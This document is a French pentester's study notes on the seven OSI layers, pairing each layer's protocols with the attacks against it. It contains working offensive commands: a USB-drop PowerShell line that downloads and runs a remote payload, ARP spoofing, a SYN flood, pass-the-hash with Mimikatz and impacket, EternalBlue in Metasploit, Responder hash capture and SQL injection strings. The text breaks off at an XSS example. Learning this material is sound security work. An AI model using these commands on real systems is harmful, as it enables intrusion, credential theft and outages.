# Modèle OSI — Notes complètes

> Mes notes de référence sur les 7 couches OSI : protocoles, mécanismes internes, et vecteurs d'attaque associés.  

---

## Table des matières

1. [Pourquoi le modèle OSI ?](#1-pourquoi-le-modèle-osi-)
2. [Vue d'ensemble des 7 couches](#2-vue-densemble-des-7-couches)
3. [Couche 1 — Physique](#3-couche-1--physique-physical)
4. [Couche 2 — Liaison de données](#4-couche-2--liaison-de-données-data-link)
5. [Couche 3 — Réseau](#5-couche-3--réseau-network)
6. [Couche 4 — Transport](#6-couche-4--transport)
7. [Couche 5 — Session](#7-couche-5--session)
8. [Couche 6 — Présentation](#8-couche-6--présentation-presentation)
9. [Couche 7 — Application](#9-couche-7--application)
10. [Le voyage d'un paquet HTTP — les 7 couches en action](#10-le-voyage-dun-paquet-http--les-7-couches-en-action)
11. [Mapping couches / outils pentest](#11-mapping-couches--outils-pentest)
12. [Mémo rapide](#12-mémo-rapide)

---

## 1. Pourquoi le modèle OSI ?

Le modèle OSI (Open Systems Interconnection) a été créé en 1984 par l'ISO pour standardiser la façon dont les systèmes informatiques communiquent entre eux. Avant lui, chaque constructeur faisait sa propre sauce — un ordinateur IBM ne pouvait pas parler à un DEC sans middleware propriétaire.

L'idée centrale est simple : **découper la communication réseau en 7 couches indépendantes**, chacune ayant un rôle précis et ne connaissant que ses voisines directes. Comme une chaîne de montage — chaque poste fait son boulot, passe le résultat au suivant, sans se soucier de ce qui se passe deux postes plus loin.

**Pourquoi c'est fondamental en cybersécurité :**

Chaque attaque réseau ou applicative cible une couche précise. Si je ne sais pas à quelle couche opère un outil ou une technique, je travaille à l'aveugle. Quand je lance `nmap`, je travaille en couche 3 et 4. Quand j'utilise Burp Suite, je travaille en couche 7. Quand je fais de l'ARP spoofing, je travaille en couche 2. La couche détermine l'outil, le vecteur d'attaque, et la surface exposée.

**Modèle OSI vs modèle TCP/IP :**

En pratique sur internet, c'est le modèle TCP/IP (4 couches) qui est utilisé, pas l'OSI (7 couches). Mais l'OSI reste la référence pédagogique universelle parce qu'il est plus granulaire. Le mapping est simple :

| Modèle OSI | Modèle TCP/IP |
|---|---|
| Couche 7 Application | Couche Application |
| Couche 6 Présentation | Couche Application |
| Couche 5 Session | Couche Application |
| Couche 4 Transport | Couche Transport |
| Couche 3 Réseau | Couche Internet |
| Couche 2 Liaison | Couche Accès réseau |
| Couche 1 Physique | Couche Accès réseau |

---

## 2. Vue d'ensemble des 7 couches

```
┌─────────────────────────────────────────────────────────────┐
│  #  │  Nom          │  Unité      │  Protocoles clés        │
├─────────────────────────────────────────────────────────────┤
│  7  │  Application  │  Données    │  HTTP, DNS, FTP, SMTP   │
│  6  │  Présentation │  Données    │  TLS/SSL, JPEG, JSON    │
│  5  │  Session      │  Données    │  SMB, NetBIOS, RPC      │
├─────────────────────────────────────────────────────────────┤
│  4  │  Transport    │  Segment    │  TCP, UDP, QUIC         │
├─────────────────────────────────────────────────────────────┤
│  3  │  Réseau       │  Paquet     │  IP, ICMP, ARP, BGP     │
│  2  │  Liaison      │  Trame      │  Ethernet, Wi-Fi, ARP   │
│  1  │  Physique     │  Bit        │  RJ45, fibre, Wi-Fi RF  │
└─────────────────────────────────────────────────────────────┘
```

**Ma règle de lecture :**

* Les couches **hautes (5-6-7)** concernent les applications et les logiciels. C'est là que vit Burp Suite.
* La couche **4 (Transport)** est la frontière — elle garantit que les données arrivent bien.
* Les couches **basses (1-2-3)** concernent le réseau physique et logique. C'est là que vivent nmap, Wireshark, et les attaques réseau.

**Le principe d'encapsulation :**

Quand j'envoie une requête HTTP, chaque couche **enveloppe** la donnée dans son propre format avant de la passer à la couche du dessous :

```
[Données HTTP]
→ Couche 6 chiffre avec TLS         → [TLS record [données HTTP]]
→ Couche 4 découpe en segments TCP  → [TCP header [TLS record [données]]]
→ Couche 3 ajoute l'IP              → [IP header [TCP [TLS [données]]]]
→ Couche 2 ajoute Ethernet          → [Eth header [IP [TCP [TLS [données]]]] FCS]
→ Couche 1 transforme en signal     → 101010110001...
```

À la réception, chaque couche **désencapsule** elle lit son header, enlève l'enveloppe, et passe le contenu à la couche du dessus.

---

## 3. Couche 1 — Physique (Physical)

### Rôle

La couche la plus basse de toutes. Elle ne s'occupe que d'une chose : **transporter des bits d'un point A à un point B sous forme de signal physique**. Pas de logique, pas d'adressage, pas de protocole à proprement parler. Juste des 0 et des 1 encodés sous forme de tension électrique, d'impulsion lumineuse, ou d'onde radio.

C'est la couche du câble, de la prise RJ45, de l'antenne Wi-Fi, de la fibre optique.

### Comment ça fonctionne

Un bit `1` peut être représenté par une tension de +2,5V, et un bit `0` par -2,5V (encodage NRZ). Sur une fibre optique, ce sera une impulsion laser vs l'absence d'impulsion. Sur Wi-Fi, une variation de phase ou d'amplitude d'une onde radio.

Le débit dépend du medium :

| Support | Débit typique | Distance max |
|---|---|---|
| Ethernet RJ45 Cat 5e | 1 Gbps | 100 m |
| Ethernet Cat 6a | 10 Gbps | 100 m |
| Fibre monomode | 100 Gbps+ | 80 km+ |
| Wi-Fi 6 (802.11ax) | ~9,6 Gbps théoriques | ~50 m indoor |

La couche 1 ne sait pas si les bits qu'elle transporte sont un email, une vidéo YouTube, ou une payload d'attaque. Elle transporte, point.

### Ce que cette couche ne fait PAS

Elle ne corrige pas les erreurs, ne réorganise pas les bits, ne sait pas d'où vient la donnée ni où elle doit aller. Tout ça, c'est le boulot des couches supérieures.

### Attaques et vecteurs offensifs

**Physical tap (écoute physique)**  
Brancher un dispositif sur un câble réseau pour capturer tout le trafic qui passe. Simple sur un réseau non chiffré.

**Rogue hardware — USB Rubber Ducky**  
Un Rubber Ducky est une clé USB qui se fait passer pour un clavier HID (Human Interface Device) auprès du système. Quand quelqu'un la branche, l'OS voit un "clavier légitime" qui tape automatiquement des commandes à 1000 frappes/seconde. C'est une attaque couche 1 parce que l'OS fait confiance au signal physique USB avant même que ses défenses logicielles aient chargé.

```
Attaque type "drop USB" :
1. Je programme une clé Rubber Ducky avec un reverse shell PowerShell
2. Je la laisse sur le parking de la cible (social engineering)
3. Un employé curieux la branche
4. Le "clavier" tape automatiquement :
   powershell -c "IEX(New-Object Net.WebClient).DownloadString('http://mon-serveur/payload.ps1')"
5. J'ai un shell sur le réseau interne
```

**Wi-Fi Evil Twin**  
Créer un point d'accès Wi-Fi avec le même SSID qu'un réseau légitime. Les appareils se connectent automatiquement — tout leur trafic passe par moi. C'est du Man-in-the-Middle initié à la couche physique radio.

**Wiretapping / écoute hertzienne**  
Avec une antenne directionnelle et un SDR (Software Defined Radio comme HackRF), on peut intercepter des communications radio non chiffrées à distance. Utile contre des téléphones DECT, des badges RFID, ou des communications industrielles legacy.

**Flipper Zero**  
Outil multi-protocoles qui opère sur les fréquences radio (433 MHz, 868 MHz, NFC, RFID). Peut lire des badges de contrôle d'accès, rejouer des codes de télécommandes, ou analyser des signaux radio.

### Outils

| Outil | Usage |
|---|---|
| HackRF One | SDR — émission/réception radio jusqu'à 6 GHz |
| Flipper Zero | Multi-protocoles radio (NFC, RFID, sub-GHz) |
| USB Rubber Ducky | Injection de frappes clavier via USB |
| OMG Cable | Câble Lightning/USB avec puce d'attaque intégrée |
| Wireshark (mode promiscuous) | Capture de tout le trafic sur le réseau local |

---

## 4. Couche 2 — Liaison de données (Data Link)

### Rôle

La couche 2 gère la **communication directe entre deux machines sur le même réseau physique** (même segment réseau, même LAN). Elle introduit les **adresses MAC** (Media Access Control) — des identifiants physiques uniques gravés dans chaque carte réseau.

Là où la couche 1 ne voit que des bits, la couche 2 les organise en **trames** (frames) avec un header contenant les adresses MAC source et destination.

**La distinction couche 2 vs couche 3 :**

* Couche 2 = communication sur le LAN (réseau local, même switch)
* Couche 3 = communication entre réseaux différents (internet, routage IP)

### Adresses MAC

Une adresse MAC ressemble à `aa:bb:cc:dd:ee:ff` — 6 octets en hexadécimal. Les 3 premiers octets identifient le fabricant (OUI — Organizationally Unique Identifier). Les 3 derniers sont un identifiant unique attribué par le fabricant.

```
aa:bb:cc = Fabricant (ex: 00:1A:2B = Cisco)
dd:ee:ff = Numéro unique de la carte
```

Contrairement aux IP, les MAC ne se routent pas sur internet. Elles restent sur le segment local.

### Le protocole ARP — le talon d'Achille de la couche 2

ARP (Address Resolution Protocol) fait le lien entre l'IP (couche 3) et le MAC (couche 2). Quand ma machine veut envoyer un paquet à `192.168.1.1`, elle ne connaît que l'IP — elle a besoin du MAC pour construire la trame Ethernet. ARP envoie donc un **broadcast** (message à tout le monde) :

```
ARP Request (envoyé à FF:FF:FF:FF:FF:FF = tout le monde) :
"Qui a l'adresse IP 192.168.1.1 ? Dites-le à aa:bb:cc:dd:ee:ff"

ARP Reply (envoyé en unicast par la machine concernée) :
"192.168.1.1 c'est moi, mon MAC est 11:22:33:44:55:66"
```

Le résultat est stocké dans le **cache ARP** pour éviter de re-demander à chaque fois.

**Le problème fondamental : ARP n'a aucune authentification.** N'importe qui peut envoyer une ARP Reply sans avoir été sollicité. C'est le fondement de l'ARP spoofing.

### Ethernet et les trames

```
┌──────────────────────────────────────────────────────────────┐
│ Dest MAC (6B) │ Src MAC (6B) │ Type (2B) │ Données │ FCS    │
│ ff:ff:ff:... │ aa:bb:cc:... │ 0x0800    │ payload │ 4B CRC │
└──────────────────────────────────────────────────────────────┘
```

* `Type 0x0800` = IPv4 dedans
* `Type 0x0806` = ARP dedans
* `FCS` = Frame Check Sequence, un CRC pour détecter les erreurs de transmission

### Attaques et vecteurs offensifs

**ARP Spoofing / ARP Poisoning**  
L'attaque couche 2 la plus classique. J'envoie des ARP Replies forgées pour empoisonner le cache ARP des victimes.

```
Scénario :
Réseau : Victime (192.168.1.10), Routeur/Gateway (192.168.1.1), Moi (192.168.1.50)

J'envoie à la victime :
ARP Reply : "192.168.1.1 a le MAC aa:aa:aa:aa:aa:aa (mon propre MAC)"

J'envoie au routeur :
ARP Reply : "192.168.1.10 a le MAC aa:aa:aa:aa:aa:aa (mon propre MAC)"

Résultat :
Victime → [pense envoyer au routeur] → envoie en fait à moi
Routeur → [pense répondre à la victime] → envoie en fait à moi
→ Man-in-the-Middle : tout le trafic passe par moi
```

```bash
# Avec arpspoof (dsniff)
echo 1 > /proc/sys/net/ipv4/ip_forward  # activer le forwarding pour ne pas couper le trafic
arpspoof -i eth0 -t 192.168.1.10 192.168.1.1   # empoisonner la victime
arpspoof -i eth0 -t 192.168.1.1 192.168.1.10   # empoisonner le routeur
```

**MAC Flooding**  
Inonder un switch avec des milliers de trames ayant des MAC sources forgées différentes. La table CAM du switch (qui associe MAC → port) sature → le switch se met à broadcaster tout le trafic sur tous les ports, comme un hub. Je peux alors sniffer tout ce qui passe.

**VLAN Hopping**  
Les VLANs sont censés isoler des segments réseau virtuels sur un même switch physique. Avec une technique appelée "double tagging", on peut forger une trame avec deux tags 802.1Q pour traverser un VLAN normalement inaccessible.

**Rogue Access Point**  
Créer un point d'accès Wi-Fi frauduleux qui imite un réseau légitime. Les clients s'y connectent automatiquement (surtout si on jam le vrai AP), et tout leur trafic passe par nous.

### Outils

| Outil | Usage |
|---|---|
| arpspoof | ARP spoofing (paquet dsniff) |
| Bettercap | Framework MitM complet (ARP, DNS, HTTP) |
| ettercap | ARP poisoning + sniffing interactif |
| macchanger | Changer son adresse MAC |
| Wireshark | Analyser les trames Ethernet et ARP |
| aircrack-ng | Suite Wi-Fi (capture, crack WPA2, deauth) |

---

## 5. Couche 3 — Réseau (Network)

### Rôle

La couche 3 introduit le concept de **routage** — la capacité d'envoyer des données entre des réseaux différents, pas seulement sur le LAN local. Elle utilise des **adresses IP** (logiques, contrairement aux MAC qui sont physiques) et découpe les données en **paquets**.

Si la couche 2 dit "je livre ce colis à mon voisin direct", la couche 3 dit "je livre ce colis à quelqu'un de l'autre côté du monde, en passant par plusieurs intermédiaires (routeurs)".

### Le protocole IP

Une adresse IPv4 est sur 32 bits, notée en 4 octets décimaux : `192.168.1.42`.

```
En binaire : 11000000.10101000.00000001.00101010
              192      .168      .1        .42
```

L'adresse IP se compose de deux parties :
* La **partie réseau** (identifie le réseau)
* La **partie hôte** (identifie la machine sur ce réseau)

Le **masque de sous-réseau** dit comment diviser les 32 bits. `/24` (ou `255.255.255.0`) = les 24 premiers bits sont le réseau, les 8 derniers sont l'hôte → 254 adresses utilisables.

**Entête IP — ce que je vois dans Wireshark :**

```
┌─────────────────────────────────────────────────────────────────┐
│ Ver(4b) │ IHL(4b) │ TOS(8b)  │ Total Length (16b)             │
│ Identification (16b)         │ Flags(3b) │ Fragment Offset(13b)│
│ TTL (8b) │ Protocol (8b)     │ Header Checksum (16b)           │
│ Source IP (32b)                                                  │
│ Destination IP (32b)                                             │
│ Options (variable)                                               │
└─────────────────────────────────────────────────────────────────┘
```

**TTL (Time To Live)**  
Compteur décrémenté à chaque routeur traversé. Quand il atteint 0, le paquet est détruit et un message ICMP "Time Exceeded" est renvoyé à l'expéditeur. Les valeurs initiales varient selon l'OS :

| OS | TTL initial |
|---|---|
| Linux / Unix | 64 |
| Windows | 128 |
| Cisco IOS | 255 |
| macOS | 64 |

En pentest, si je reçois un paquet avec TTL=119, je sais que la cible est probablement Windows (128 - 9 sauts = 119). C'est du **fingerprinting OS passif** — aucune interaction directe nécessaire.

**Protocol**  
Indique ce qui est encapsulé dans le paquet IP : `6` = TCP, `17` = UDP, `1` = ICMP.

### ICMP — Le protocole de diagnostic

ICMP (Internet Control Message Protocol) opère en couche 3. C'est lui derrière `ping` et `traceroute`.

```bash
# ping = envoi d'ICMP Echo Request, attente d'ICMP Echo Reply
ping 8.8.8.8
→ ICMP type 8 (Echo Request) → 8.8.8.8
← ICMP type 0 (Echo Reply)   ← 8.8.8.8

# traceroute = envoie des paquets avec TTL croissant (1, 2, 3...)
# Chaque routeur qui décrémente TTL à 0 renvoie un ICMP "Time Exceeded"
# → on cartographie le chemin complet
traceroute target.com
1  192.168.1.1   0.5ms   (ma box)
2  10.0.0.1      8ms     (FAI niveau 1)
3  72.14.196.1   12ms    (backbone)
```

### Attaques et vecteurs offensifs

**IP Spoofing**  
Forger le champ "Source IP" d'un paquet IP pour se faire passer pour une autre machine. Utilisé massivement dans les attaques DDoS par amplification.

```
Amplification DNS :
1. Je forge une requête DNS avec Source IP = victime
2. J'envoie cette requête à des serveurs DNS ouverts
3. Les serveurs répondent à la victime avec de gros paquets
4. Facteur d'amplification : jusqu'à 70x le volume envoyé
```

**Scanning réseau avec nmap**

```bash
# Découverte de machines actives (ICMP ping sweep)
nmap -sn 192.168.1.0/24

# OS fingerprinting via TTL et options IP
nmap -O 192.168.1.1

# Traceroute + scan combinés
nmap --traceroute 192.168.1.1
```

**TTL Manipulation**  
En forgeant des paquets avec des TTL calculés, on peut faire en sorte qu'un paquet soit vu par un IDS (qui reçoit la première version) mais rejeté par la cible (qui reçoit une version différente avec TTL expiré). Technique d'évasion IDS avancée.

**BGP Hijacking**  
BGP (Border Gateway Protocol) gère le routage entre les grands opérateurs internet. Une mauvaise annonce de route BGP peut rediriger du trafic mondial. Des incidents réels ont dérouté le trafic AWS et Google. Hors scope pentest standard, mais critique en sécurité des infrastructures.

### Outils

| Outil | Usage |
|---|---|
| nmap | Scanner de ports, OS fingerprinting, découverte réseau |
| Wireshark | Analyse de paquets IP/ICMP en temps réel |
| Scapy | Forge de paquets IP/TCP/UDP/ICMP en Python |
| hping3 | Forge et envoi de paquets réseau (scan, flood, spoof) |
| masscan | Scanner de ports ultra-rapide (millions/sec) |
| traceroute | Cartographie du chemin réseau |

---

## 6. Couche 4 — Transport

### Rôle

La couche 4 est la **frontière entre le réseau et les applications**. Son rôle : garantir (ou non) que les données arrivent complètes, dans l'ordre, et sans erreur. Elle introduit la notion de **ports** — des numéros qui permettent à une même machine d'avoir plusieurs communications simultanées.

Deux protocoles dominent :
* **TCP** (Transmission Control Protocol) : fiable, ordonné, contrôle d'erreur
* **UDP** (User Datagram Protocol) : rapide, pas de garantie, pas de connexion

### TCP — le protocole fiable

TCP est **orienté connexion** : avant d'échanger des données, les deux parties doivent établir une connexion via le **handshake en 3 étapes**.

```
Client                    Serveur
  │                          │
  │──── SYN ────────────────►│   "Je veux me connecter, mon ISN est X"
  │                          │
  │◄─── SYN-ACK ─────────────│   "OK, mon ISN est Y, j'accuse réception de X+1"
  │                          │
  │──── ACK ────────────────►│   "Reçu Y+1, connexion établie"
  │                          │
  │══════ DONNÉES ══════════►│   HTTP, TLS, etc.
  │                          │
  │──── FIN ────────────────►│   "Je veux fermer"
  │◄─── FIN-ACK ─────────────│
  │──── ACK ────────────────►│   Connexion fermée proprement
```

**Flags TCP :**

| Flag | Rôle |
|---|---|
| `SYN` | Synchronise — initie une connexion |
| `ACK` | Acquittement — confirme la réception |
| `FIN` | Fermeture propre |
| `RST` | Réinitialisation brutale (connexion coupée) |
| `PSH` | Push — envoie immédiatement sans bufferiser |
| `URG` | Urgent — données prioritaires |

### UDP — le protocole rapide

UDP ne fait pas de handshake, ne vérifie pas si les paquets sont arrivés, ne les réordonne pas. Il envoie et c'est tout. En contrepartie, il est beaucoup plus rapide et a un overhead minimal.

Usages typiques d'UDP :
* DNS (requêtes courtes, une réponse suffit)
* VoIP et streaming vidéo (mieux vaut perdre une frame que figer)
* Jeux en ligne (latence prioritaire sur la fiabilité)
* QUIC (protocole de HTTP/3, UDP + fiabilité implémentée en couche applicative)

### Les ports

| Plage | Nom | Exemples |
|---|---|---|
| 0-1023 | Ports bien connus (root requis) | 80 HTTP, 443 HTTPS, 22 SSH, 25 SMTP, 53 DNS |
| 1024-49151 | Ports enregistrés | 8080 HTTP alt, 3306 MySQL, 5432 PostgreSQL |
| 49152-65535 | Ports éphémères (dynamiques) | Ports source choisis par l'OS pour chaque connexion |

```
Quand mon navigateur se connecte à https://google.com:443 :
Port destination : 443 (HTTPS, côté serveur)
Port source : 54832 (éphémère, choisi par mon OS)

→ La paire (IP source, port source, IP dest, port dest) identifie une connexion TCP unique
→ C'est ce qui permet d'avoir 200 onglets ouverts simultanément
```

### Attaques et vecteurs offensifs

**SYN Flood (DDoS)**  
Envoyer des milliers de SYN sans jamais envoyer le ACK final. Le serveur alloue des ressources pour chaque "demi-connexion" en attente. Sa table sature → il ne peut plus accepter de vraies connexions.

```bash
hping3 -S --flood -V -p 80 192.168.1.1
```

**Port Scanning — techniques nmap**

```bash
# TCP Connect Scan (classique, laisse des traces dans les logs)
nmap -sT target.com

# SYN Scan (stealth — n'envoie jamais le ACK final, moins de logs)
nmap -sS target.com

# UDP Scan (plus lent — pas de handshake pour confirmer l'ouverture)
nmap -sU target.com

# Scans furtifs avec paquets forgés
nmap -sF target.com   # FIN scan
nmap -sN target.com   # NULL scan (aucun flag)
nmap -sX target.com   # XMAS scan (FIN+PSH+URG)

# Détection de version des services
nmap -sV -p 22,80,443 target.com

# Scripts NSE pour vulnérabilités connues
nmap --script vuln target.com
nmap --script http-sql-injection target.com
```

**UDP Amplification (DDoS)**

| Protocole | Facteur d'amplification |
|---|---|
| DNS | jusqu'à 70x |
| NTP | jusqu'à 556x |
| Memcached | jusqu'à 51200x |

**QUIC Bypass**  
HTTP/3 utilise QUIC (UDP port 443). Certains pare-feux filtrant uniquement TCP/443 laissent passer QUIC. Technique d'évasion de plus en plus documentée.

### Outils

| Outil | Usage |
|---|---|
| nmap | Scanning TCP/UDP, détection de services |
| netcat (nc) | Connexions TCP/UDP manuelles, reverse shells |
| hping3 | Forge de paquets TCP/UDP, flood |
| masscan | Scan de ports ultra-rapide |
| Wireshark | Analyse des segments TCP/UDP |

---

## 7. Couche 5 — Session

### Rôle

La couche 5 gère le **cycle de vie des sessions** — l'ouverture, le maintien, et la fermeture d'un dialogue entre deux applications. Si la couche 4 (TCP) garantit la livraison des paquets, la couche 5 gère la "conversation" dans son ensemble : qui parle quand, comment reprendre si la connexion est interrompue, comment synchroniser les échanges.

En pratique, la frontière entre couche 5 et couches 6-7 est floue dans les implémentations réelles. Mais certains protocoles vivent clairement ici.

### Protocoles clés

**SMB (Server Message Block)**  
Protocole de partage de fichiers et d'imprimantes sur les réseaux Windows. Il tourne sur le port TCP 445 et opère en couche 5.

```
Flux d'une session SMB :
1. TCP Connect (port 445) → couche 4
2. SMB NEGOTIATE → accord sur la version SMB
3. SMB SESSION_SETUP → authentification (NTLM ou Kerberos)
4. SMB TREE_CONNECT → connexion à un partage (\\serveur\partage)
5. Opérations : CREATE, READ, WRITE, CLOSE
6. SMB LOGOFF → fermeture de session
```

**NetBIOS**  
Protocole legacy Windows pour la résolution de noms sur le LAN. Encore très présent en entreprise — et vecteur d'attaque actif.

**RPC (Remote Procedure Call)**  
Permet à un programme d'exécuter une fonction sur une autre machine comme si elle était locale. Windows l'utilise massivement pour les services d'administration distante.

### Attaques et vecteurs offensifs

**Pass-the-Hash (PtH)**  
En Windows, l'authentification NTLM ne nécessite pas le mot de passe en clair — elle nécessite le **hash NTLM**. Si je le vole (via Mimikatz sur une machine compromise), je peux l'utiliser directement pour m'authentifier sur SMB sans jamais casser le mot de passe.

```
Scénario Pass-the-Hash :
1. Je compromets une machine via une autre faille
2. J'extrais les hashes NTLM avec Mimikatz :
   sekurlsa::logonpasswords
   → [NTLM] : a87f3a337d73085c45f9416be5787d86
3. J'utilise ce hash pour me connecter à d'autres machines :
   impacket-psexec administrateur@192.168.1.10 -hashes :a87f3a337d73085c45f9416be5787d86
4. J'ai un shell sans connaître le mot de passe
```

**EternalBlue (MS17-010)**  
Bug dans l'implémentation SMBv1 de Windows — exécution de code à distance sans authentification. Exploitée par WannaCry en 2017. Référence incontournable.

```bash
# Dans Metasploit
use exploit/windows/smb/ms17_010_eternalblue
set RHOSTS 192.168.1.10
set LHOST 192.168.1.50
run
```

**Credential Capture avec Responder**  
Responder écoute les broadcasts NetBIOS et LLMNR sur le LAN. Quand une machine cherche un partage réseau inexistant, Responder répond "c'est moi" et capte le hash NTLM envoyé lors de la tentative d'authentification.

```bash
# Lancer Responder en écoute
python3 Responder.py -I eth0 -wrf

# Une machine tente d'accéder à \\inexistant\share
# → Responder capture le hash NTLMv2 :
[SMB] NTLMv2-SSP Hash : WORKGROUP\user::MACHINE:aabbcc...:ddeeff...

# Crack hors-ligne avec hashcat
hashcat -m 5600 hash.txt /usr/share/wordlists/rockyou.txt
```

**SMB Relay**  
Au lieu de cracker le hash, je le relaie immédiatement vers une autre machine pour m'authentifier en temps réel — sans avoir besoin de le casser.

**Session Fixation**  
Une application web génère un ID de session avant l'authentification et le conserve après. J'impose un ID connu à la victime via un lien forgé, j'attends qu'elle se connecte, et j'utilise ensuite ce même ID pour accéder à sa session authentifiée.

### Outils

| Outil | Usage |
|---|---|
| Responder | Capture de hashes NTLM via NBT-NS/LLMNR poisoning |
| Impacket | Suite Python pour attaques SMB/LDAP/Kerberos |
| CrackMapExec (CME) | Swiss army knife du pentest Active Directory |
| Metasploit | Exploitation SMB, RPC |
| Mimikatz | Extraction de credentials Windows en mémoire |
| hashcat | Cracking de hashes NTLM, NTLMv2 |

---

## 8. Couche 6 — Présentation (Presentation)

### Rôle

La couche 6 est le **traducteur et le protecteur des données**. Son rôle : s'assurer que les données envoyées par une application sont compréhensibles par l'application réceptrice. Elle gère trois fonctions :

* **L'encodage / décodage** : convertir les données dans un format universel (UTF-8, ASCII, Base64)
* **La compression** : réduire la taille des données (gzip, deflate)
* **Le chiffrement** : protéger les données en transit (TLS/SSL)

### TLS/SSL — le chiffrement de la couche 6

TLS (Transport Layer Security) c'est ce qui transforme HTTP en HTTPS. Il opère entre la couche 4 (TCP) et la couche 7 (HTTP).

**Le handshake TLS 1.3 :**

```
Client                                          Serveur
  │                                                │
  │──── ClientHello ──────────────────────────────►│
  │     (versions TLS supportées, suites chiffrées,│
  │      clé publique Diffie-Hellman, nonce)        │
  │                                                │
  │◄─── ServerHello + Certificate + Finished ──────│
  │     (suite retenue, certificat X.509,           │
  │      clé publique DH serveur, MAC de fin)       │
  │                                                │
  │──── Finished ──────────────────────────────────►│
  │                                                │
  │══════════ Données HTTP chiffrées ══════════════►│
```

Avec TLS 1.3, le handshake ne prend qu'un seul aller-retour (1-RTT). Pour les connexions répétées, TLS 1.3 permet même 0-RTT.

**Les suites cryptographiques (cipher suites) :**

```
TLS_ECDHE_RSA_WITH_AES_256_GCM_SHA384
      ↑         ↑         ↑        ↑
  Échange    Signature  Chiffr.   HMAC
  de clés              symétrique
```

**Suites à éviter (obsolètes / vulnérables) :**

| Suite | Problème |
|---|---|
| `*_RC4_*` | RC4 cassé, biais statistiques connus |
| `*_NULL_*` | Pas de chiffrement |
| `*_EXPORT_*` | Clés 40-56 bits (affaibli volontairement) |
| `*_DES_*` ou `*_3DES_*` | DES cassé, 3DES vulnérable à SWEET32 |
| `TLS_RSA_*` (sans ECDHE) | Pas de Perfect Forward Secrecy |

### Encodage Base64

Base64 encode des données binaires en ASCII imprimable. **Important : Base64 n'est PAS du chiffrement.** C'est de l'encodage — décodable en quelques secondes.

```bash
# Encoder
echo -n "admin:password" | base64
→ YWRtaW46cGFzc3dvcmQ=

# Décoder
echo "YWRtaW46cGFzc3dvcmQ=" | base64 -d
→ admin:password
```

Je rencontre Base64 partout en pentest : dans les JWT, dans les headers `Authorization: Basic`, dans les payloads SAML, dans les cookies.

### Comment Burp Suite intercepte HTTPS

C'est un point que je trouve important à comprendre. Burp se positionne comme "proxy de confiance" entre mon navigateur et le serveur :

```
Navigateur → [HTTPS vers Burp CA] → Burp → [HTTPS vers serveur]
                   ↑ Je vois tout en clair dans Burp ici
```

Le navigateur fait confiance à Burp grâce à son certificat CA que j'installe manuellement. Burp déchiffre le trafic TLS côté navigateur, me laisse le voir et le modifier, puis le rechiffre pour l'envoyer au vrai serveur. Sans ce certificat installé, le navigateur lancerait une alerte de sécurité.

### Attaques et vecteurs offensifs

**SSL Stripping**  
Forcer une connexion HTTPS à se downgrader en HTTP. En MitM (via ARP spoofing), je réponds en HTTP à la victime tout en maintenant HTTPS avec le serveur. La victime croit être sur HTTP, je vois tout en clair.

```
Victime → [HTTP] → Moi → [HTTPS] → Serveur
```

Protection côté serveur : HSTS (HTTP Strict Transport Security).

**Downgrade Attack — POODLE, BEAST, DROWN**  
Forcer une connexion à utiliser une version TLS plus ancienne et vulnérable. L'attaquant injecte des erreurs pour faire croire aux deux parties que TLS 1.3 n'est pas supporté.

```bash
# Vérifier les versions TLS supportées et les suites activées
testssl.sh https://target.com

# Scanner les vulnérabilités TLS avec nmap
nmap --script ssl-enum-ciphers -p 443 target.com
nmap --script ssl-poodle -p 443 target.com
nmap --script ssl-heartbleed -p 443 target.com
```

**Heartbleed (CVE-2014-0160)**  
Bug dans OpenSSL — une extension TLS "Heartbeat" permettait de lire jusqu'à 64 Ko de mémoire du serveur par requête forgée. En bouclant, on pouvait extraire des clés privées TLS, des mots de passe, des sessions. Référence historique majeure.

### Outils

| Outil | Usage |
|---|---|
| testssl.sh | Audit complet de la configuration TLS |
| SSLscan | Scan des versions et suites TLS |
| sslstrip | SSL stripping (nécessite MitM couche 2) |
| Wireshark | Analyse TLS (déchiffrement si clé disponible) |
| Burp Suite | Proxy TLS — intercepte HTTPS |
| openssl | CLI pour tests manuels TLS |

---

## 9. Couche 7 — Application

### Rôle

La couche 7, c'est le territoire où se joue 90% du pentest web. C'est la couche que l'utilisateur touche directement : les navigateurs, les APIs, les emails, les DNS. Elle définit les **protocoles d'application** — le langage que parlent deux logiciels pour se comprendre.

Toutes les couches en dessous n'existent que pour que la couche 7 puisse fonctionner.

### HTTP — le protocole central

Voir mes [notes HTTP dédiées](./wiki-http-burp-fondamentaux.md) pour le détail complet. Structure d'une requête :

```http
POST /api/users/login HTTP/1.1
Host: target.com
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64)
Content-Type: application/json
Content-Length: 45
Authorization: Bearer eyJhbGciOiJIUzI1NiJ9...
Cookie: session=a3f9b2c1; theme=dark

{"username": "admin", "password": "test1234"}
```

### DNS — le carnet d'adresses d'Internet

DNS (Domain Name System) tourne sur le port UDP/53 (TCP/53 pour les grosses réponses). Il traduit les noms de domaine en adresses IP.

```
Je tape : https://google.com
           ↓
1. Mon OS vérifie son cache DNS local
2. Sinon, demande au résolveur DNS de mon FAI (ou 8.8.8.8)
3. Résolveur interroge les Root Servers (.)
4. Root Servers renvoient vers les TLD servers (.com)
5. TLD servers renvoient vers les NS de google.com
6. NS de google.com répond : 142.250.74.46
```

**Types d'enregistrements DNS importants :**

| Type | Rôle | Exemple |
|---|---|---|
| A | Domaine → IPv4 | `google.com → 142.250.74.46` |
| AAAA | Domaine → IPv6 | `google.com → 2607:f8b0:...` |
| CNAME | Alias vers un autre domaine | `www.example.com → example.com` |
| MX | Serveur mail | `example.com → mail.example.com` |
| TXT | Texte arbitraire (SPF, DKIM) | `v=spf1 include:...` |
| NS | Serveurs de noms autoritaires | `example.com → ns1.provider.com` |
| PTR | IP → Domaine (reverse DNS) | `142.250.74.46 → google.com` |

**DNS en reconnaissance offensive :**

```bash
# Résolution simple
dig target.com
dig target.com ANY    # tous les enregistrements

# Reverse DNS
dig -x 93.184.216.34

# Tentative de transfert de zone (récupérer toute la cartographie DNS)
dig axfr @ns1.target.com target.com
# Si le serveur est mal configuré → toute l'arborescence DNS interne exposée

# Énumération de sous-domaines
subfinder -d target.com
amass enum -d target.com
```

### Attaques couche 7 — les fondamentaux

**SQL Injection (SQLi)**

```
URL vulnérable : https://target.com/user?id=1
Injection : https://target.com/user?id=1 OR 1=1--
SQL résultant : SELECT * FROM users WHERE id=1 OR 1=1--
→ Retourne tous les utilisateurs
```

```
Blind SQLi (pas de retour visible) :
https://target.com/user?id=1 AND SLEEP(5)--
→ Si la réponse prend 5 secondes, la cible est vulnérable
```

**Cross-Site Scripting (XSS)**

```html
